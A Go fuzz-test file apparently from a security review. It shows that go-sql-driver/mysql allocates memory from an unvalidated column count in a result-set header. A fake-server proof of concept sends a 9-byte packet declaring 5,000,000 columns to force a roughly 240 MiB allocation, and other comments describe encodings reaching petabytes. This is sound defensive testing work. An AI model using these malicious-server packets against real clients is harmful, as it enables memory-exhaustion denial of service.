// Allocation-size (memory-exhaustion) companion to mysql_fuzz_test.go's
// Finding D, landed separately in fuzz-corpus PR #24
// (branch libs-mysql-declared-shape-fuzz):
//
//	Finding D — readResultSetHeaderPacket returns a fully attacker-controlled,
//	UNVALIDATED column count (readLengthEncodedInteger can return any value up
//	to 2^64-1 via the 0xfe 8-byte encoding) that flows straight into
//	readColumns' `columns := make([]mysqlField, count)` with no upper-bound
//	sanity check.
//
// PR #24 demonstrated Finding D purely as a CRASH ("makeslice: len out of
// range" on an absurdly huge count). This file asks the complementary
// question: even for a declared count that does NOT crash the allocation
// outright, is the memory it makes the client attempt disproportionate to
// the actual bytes the attacker had to send to declare it? A crash is easy
// to notice; a client that quietly balloons to hundreds of MB or more on a
// tiny malicious response, without ever panicking, is a memory-exhaustion
// DoS an ordinary crash-only fuzz pass would never surface.
//
// Verified directly against the pinned module source
// ($(go env GOMODCACHE)/github.com/go-sql-driver/mysql@v1.10.1):
//
//   - packets.go:577 (readResultSetHeaderPacket): `num, _, len :=
//     readLengthEncodedInteger(data)` then `return int(num), true, nil` —
//     no upper bound, no comparison against len(data) or against
//     mc.maxAllowedPacket, before the value is used as an element count.
//   - packets.go:705 (readColumns): `columns := make([]mysqlField, count)`
//     is the FIRST statement in the function — it runs before a single
//     column-definition packet has been read, so the allocation happens
//     purely on the strength of the declared count, with nothing yet
//     confirmed about how many column packets the server will actually
//     send.
//   - connection.go:537 (query(), text protocol — the exact path
//     FuzzMySQLResultSetHeaderPacket already drives): `rows.rs.columns,
//     err = mc.readColumns(resLen, nil)` — reachable from an ordinary,
//     argument-less Query(), i.e. every result-returning call keyorix's
//     MySQL dynamic-secrets/rotation engine makes (see mysql_fuzz_test.go's
//     package doc for the killUserConnections trust-model background).
//
// Headline finding: NO, the real driver does not validate the declared
// count against either the packet's own actual remaining bytes or any
// absolute ceiling before allocating. MySQL's own server-side documented
// limit is 4096 columns per table
// (https://dev.mysql.com/doc/refman/8.4/en/column-count-limit.html), so a
// real server can never legitimately need more than
// 4096 * 48 bytes ≈ 192 KiB for this allocation — but the client-side
// parser enforces nothing resembling that limit; it will attempt whatever
// the 9-byte 0xfe encoding says, up to and including a plan to allocate
// petabytes from a single packet no bigger than 9 bytes on the wire.
//
// Two mechanisms here, for two different levels of safety:
//
//   - FuzzMySQLResultSetHeaderAllocationBound (live-fuzzed): uses a
//     byte-for-byte MIRROR of readLengthEncodedInteger plus a
//     layout-identical mirror of the unexported mysqlField struct, and
//     only ever computes the allocation size arithmetically — it never
//     calls make() with a fuzzer-controlled count. This is deliberate:
//     the live corpus can and does mutate the 0xfe 8-byte encoding up
//     past 2^40+, and driving the REAL (unbounded) readColumns with a
//     count that large risks an unrecoverable runtime "out of memory"
//     fatal error (not a catchable panic — see the Go runtime's mallocgc)
//     that would kill the whole fuzz worker outright. Pure arithmetic is
//     100% safe to fuzz at full corpus-mutation speed and still measures
//     the exact quantity that matters: what packets.go:705 would attempt.
//   - TestMySQLResultSetHeaderAllocationBomb_PoC (single, deterministic
//     execution): drives the REAL, un-mirrored go-sql-driver/mysql client
//     end-to-end over the same net.Pipe fake-server rig mysql_fuzz_test.go
//     already established, with a declared count capped at a scale
//     (~240 MiB) that is safe to actually allocate once, proving the
//     mirror's arithmetic matches the real driver's real behavior and
//     isn't just a theoretical model.
package libsfuzz

import (
	"context"
	"database/sql"
	"encoding/binary"
	"fmt"
	"math/bits"
	"net"
	"runtime"
	"testing"
	"time"
	"unsafe"

	"github.com/go-sql-driver/mysql"
)

// ---- Byte-identical mirror of go-sql-driver/mysql@v1.10.1's unexported
// readLengthEncodedInteger (utils.go:565), copied verbatim (confirmed
// against the pinned module source) so this file can decode the exact same
// declared-count value the real driver would, without calling into the
// package's unexported internals.
func mirrorReadLengthEncodedInteger(b []byte) (uint64, bool, int) {
	if len(b) == 0 {
		return 0, true, 1
	}
	switch b[0] {
	case 0xfb: // NULL
		return 0, true, 1
	case 0xfc: // value of following 2 bytes
		return uint64(binary.LittleEndian.Uint16(b[1:])), false, 3
	case 0xfd: // value of following 3 bytes
		return uint64(mirrorGetUint24(b[1:])), false, 4
	case 0xfe: // value of following 8 bytes
		return uint64(binary.LittleEndian.Uint64(b[1:])), false, 9
	}
	return uint64(b[0]), false, 1
}

func mirrorGetUint24(b []byte) uint32 {
	return uint32(b[0]) | uint32(b[1])<<8 | uint32(b[2])<<16
}

// mirrorFieldFlag/mirrorFieldType/mirrorMysqlField reproduce fields.go's
// unexported mysqlField struct EXACTLY — same field types in the same
// order, which is all Go's struct layout depends on (names and package are
// irrelevant to size/alignment). unsafe.Sizeof on this mirror therefore
// equals the real per-element cost of packets.go:705's
// `make([]mysqlField, count)`; confirmed 48 bytes on amd64/arm64.
type mirrorFieldFlag uint16
type mirrorFieldType byte

type mirrorMysqlField struct {
	tableName string
	name      string
	length    uint32
	flags     mirrorFieldFlag
	fieldType mirrorFieldType
	decimals  byte
	charSet   uint8
}

var mirrorMysqlFieldSize = uint64(unsafe.Sizeof(mirrorMysqlField{}))

// FuzzMySQLResultSetHeaderAllocationBound fuzzes the SAME column-count
// packet body as FuzzMySQLResultSetHeaderPacket, but asks the allocation-
// size question instead of the crash question: does the number of bytes
// readColumns() would allocate stay within a bound any legitimate MySQL
// response could justify, given the number of bytes the attacker actually
// had to send to declare it?
//
// Mirrors keyorix's own FuzzDigitorusPKCS7BoundedWork
// (internal/core/digitorus_boundedwork_fuzz_test.go, built after the
// disclosed digitorus/pkcs7 memory-amplification CVE, CVE-2026-45447):
// same measurement shape (an allocation delta compared against a generous
// per-input-byte envelope), same envelope formula (64 MiB + 4 KiB per wire
// byte) — chosen there to sit far above any legitimate parse's footprint
// while still catching a multi-order-of-magnitude amplification by a wide
// margin, avoiding false positives from GC/runtime noise (KiB-MiB scale).
// For MySQL specifically the envelope is even more conservative than it
// looks: the server's own documented hard limit is 4096 columns per table
// (https://dev.mysql.com/doc/refman/8.4/en/column-count-limit.html), whose
// real allocation (4096 * 48 bytes ≈ 192 KiB) never comes remotely close to
// the 64 MiB floor — so anything that trips this bound is, by MySQL's own
// documented limits, a response no real server could ever legitimately
// send.
//
// This computes the allocation size ARITHMETICALLY via the mirror above
// rather than calling make() with a fuzzer-controlled count — see the
// package doc for why driving the real, unbounded readColumns at live-fuzz
// scale is unsafe (a large 0xfe encoding can trigger an unrecoverable
// runtime OOM, not a catchable panic).
//
// Deliberately out of scope (already covered by
// FuzzMySQLResultSetHeaderPacket / PR #24's Finding A, and not re-fuzzed
// here to keep this target's failures attributable to the allocation
// question alone): truncated multi-byte length prefixes (a bare {0xfe} or
// {0xfd, 0x01}) that would panic mirrorReadLengthEncodedInteger's own
// direct indexing exactly like the real readLengthEncodedInteger — guarded
// below by requiring the full prefix length before decoding.
//
// NOTE on omitted seeds (identical rationale to mysql_fuzz_test.go's own
// Fuzz functions): this list deliberately contains only sequences CONFIRMED
// SAFE (verified via `go test -run FuzzMySQLResultSetHeaderAllocationBound
// -v`). The live fuzzer rediscovers the amplification from these seeds
// within its first generation of mutations — confirmed empirically: a real
// `-parallel=2 -fuzztime=90s` run found
//
//	{0xfd, 0x30, 0x30, 0x30}  -> a 4-byte packet declaring 3,158,064 columns
//	                             (0x303030), implying a 151,587,072-byte
//	                             (~144.6 MiB) allocation attempt against a
//	                             67,125,248-byte envelope for that wire
//	                             size — in 0.07s, before baseline-coverage
//	                             gathering even finished its first full
//	                             mutation pass. Not added as a seed (and its
//	                             auto-saved testdata/fuzz corpus entry is
//	                             deliberately not committed), matching this
//	                             campaign's convention of documenting a
//	                             discovered failing sequence in prose rather
//	                             than checking in a permanently-red seed.
func FuzzMySQLResultSetHeaderAllocationBound(f *testing.F) {
	f.Add([]byte{0x01})             // valid: 1 column
	f.Add([]byte{0xfa})             // valid: 250 columns (single-byte boundary)
	f.Add([]byte{0xfc, 0x00, 0x10}) // valid-shaped: 4096 columns — MySQL's own documented hard limit, exactly
	f.Add([]byte{0xfc, 0xff, 0xff}) // valid-shaped: 65535 columns (2-byte encoding max)
	f.Add([]byte{})                 // empty packet body

	f.Fuzz(func(t *testing.T, headerBody []byte) {
		if len(headerBody) > 32 {
			return
		}
		if len(headerBody) == 0 {
			return // len==0 path reports NULL, not a count — nothing to measure
		}
		switch headerBody[0] {
		case 0x00, 0xff, 0xfb:
			// iOK / iERR / iLocalInFile — readResultSetHeaderPacket
			// dispatches these to handleOkPacket/handleErrorPacket/
			// handleInFileRequest BEFORE ever reaching
			// readLengthEncodedInteger; out of scope here (Findings
			// C1/C2, already covered by FuzzMySQLResultSetHeaderPacket).
			return
		case 0xfc:
			if len(headerBody) < 3 {
				return // truncated prefix — Finding A's territory, not this target's
			}
		case 0xfd:
			if len(headerBody) < 4 {
				return
			}
		case 0xfe:
			if len(headerBody) < 9 {
				return
			}
		}

		num, _, _ := mirrorReadLengthEncodedInteger(headerBody)

		// declaredAllocBytes: what packets.go:705's
		// `make([]mysqlField, int(num))` would attempt to allocate.
		// Checked multiplication — num can be up to 2^64-1 via the 0xfe
		// encoding, so the naive product overflows uint64 long before it
		// would overflow any real system's actual memory; treat overflow
		// as an automatic, maximal-severity finding rather than a
		// wrapped-around number.
		hi, lo := bits.Mul64(num, mirrorMysqlFieldSize)
		overflowed := hi != 0

		wireBytes := uint64(len(headerBody))
		limit := uint64(64<<20) + uint64(4096)*wireBytes

		if overflowed || lo > limit {
			reported := fmt.Sprintf("%d bytes", lo)
			if overflowed {
				reported = "OVERFLOW (>2^64 bytes — the declared count times 48 bytes/column does not fit in a uint64)"
			}
			t.Fatalf("ALLOCATION-BOUND: a %d-byte column-count packet (declaring %d columns) implies readColumns() would attempt to allocate %s — limit for this wire size is %d bytes; MySQL's own hard per-table column limit (4096) would need only %d bytes",
				wireBytes, num, reported, limit, 4096*mirrorMysqlFieldSize)
		}
	})
}

// TestMySQLResultSetHeaderAllocationBomb_PoC is the required concrete,
// deterministic demonstration: a 9-byte wire packet — the smallest possible
// non-trivial column-count encoding (1 indicator byte + an 8-byte uint64) —
// declaring a column count that makes the REAL, un-mirrored
// go-sql-driver/mysql client (driven end-to-end over the same net.Pipe
// fake-server rig mysql_fuzz_test.go already established, no live MySQL
// involved) actually attempt a measured allocation of roughly a quarter of
// a gigabyte.
//
// Scale chosen for CI/runner safety per this pass's brief: capped well
// under 1 GiB (a single ~240 MiB allocation is safe on any dev machine or
// CI runner) while still demonstrating a disproportion of roughly
// 26,000,000-to-1 between wire bytes sent (9) and bytes the client attempts
// to allocate. The genuinely unbounded case — the same 9-byte packet shape
// can instead encode up to 2^64-1 — is reported via pure arithmetic at the
// end (never executed; see the package doc for why).
func TestMySQLResultSetHeaderAllocationBomb_PoC(t *testing.T) {
	const declaredColumns = 5_000_000 // ~240 MiB at 48 bytes/mysqlField

	headerBody := make([]byte, 9)
	headerBody[0] = 0xfe
	binary.LittleEndian.PutUint64(headerBody[1:], uint64(declaredColumns))

	clientConn, serverConn := net.Pipe()
	serverDone := make(chan struct{})
	go func() {
		defer close(serverDone)
		defer serverConn.Close()
		_ = serverConn.SetDeadline(time.Now().Add(10 * time.Second))
		if err := runHandshakeAndAuth(serverConn); err != nil {
			return
		}
		if _, _, err := readRawPacket(serverConn); err != nil { // COM_QUERY
			return
		}
		_ = writeRawPacket(serverConn, 1, headerBody)
		// Close immediately: readColumns' make([]mysqlField, count) is the
		// FIRST statement in the function (packets.go:705) — it has
		// already run by the time the client's very next read (its
		// attempt to read the first column-definition packet) hits this
		// closed pipe and returns a clean error. No column-definition
		// packets are needed to demonstrate the allocation itself.
	}()

	cfg := baseFakeConfig(t, clientConn)
	connector, err := mysql.NewConnector(cfg)
	if err != nil {
		t.Fatalf("NewConnector: %v", err)
	}
	db := sql.OpenDB(connector)
	defer db.Close()

	runtime.GC()
	var m0, m1 runtime.MemStats
	runtime.ReadMemStats(&m0)

	func() {
		defer func() { _ = recover() }() // defensive only — this path is expected to return a clean error, not panic
		ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
		defer cancel()
		rows, qErr := db.QueryContext(ctx, "SELECT id FROM information_schema.processlist")
		if qErr == nil {
			defer rows.Close()
			for rows.Next() {
			}
		}
	}()

	runtime.ReadMemStats(&m1)
	alloc := m1.TotalAlloc - m0.TotalAlloc

	t.Logf("PoC: %d-byte wire packet declared %d columns -> readColumns() allocation measured via TotalAlloc delta: %d bytes (%.1f MiB)",
		len(headerBody), declaredColumns, alloc, float64(alloc)/(1<<20))

	// Allow 10% slack below the theoretical minimum for GC/runtime
	// bookkeeping noise; still tight enough that this fails loudly (rather
	// than silently under-reporting) if a future driver version adds a
	// bound and this allocation stops happening.
	minExpected := uint64(declaredColumns) * mirrorMysqlFieldSize * 9 / 10
	if alloc < minExpected {
		t.Fatalf("expected readColumns() to have allocated at least ~%d bytes for a declared %d-column header, only measured %d — the driver may have added a bound; re-verify Finding D is still present before treating this as fixed",
			minExpected, declaredColumns, alloc)
	}

	hugeCount := uint64(1) << 32 // arithmetic only — NOT executed, see package doc
	hugeBytes := hugeCount * mirrorMysqlFieldSize
	t.Logf("PoC (arithmetic only, not executed): the identical 9-byte packet shape could instead declare %d columns -> %d bytes (%.1f GiB) attempted from the same wire size — readColumns() has no check that would stop it",
		hugeCount, hugeBytes, float64(hugeBytes)/(1<<30))

	clientConn.Close()
	<-serverDone
}
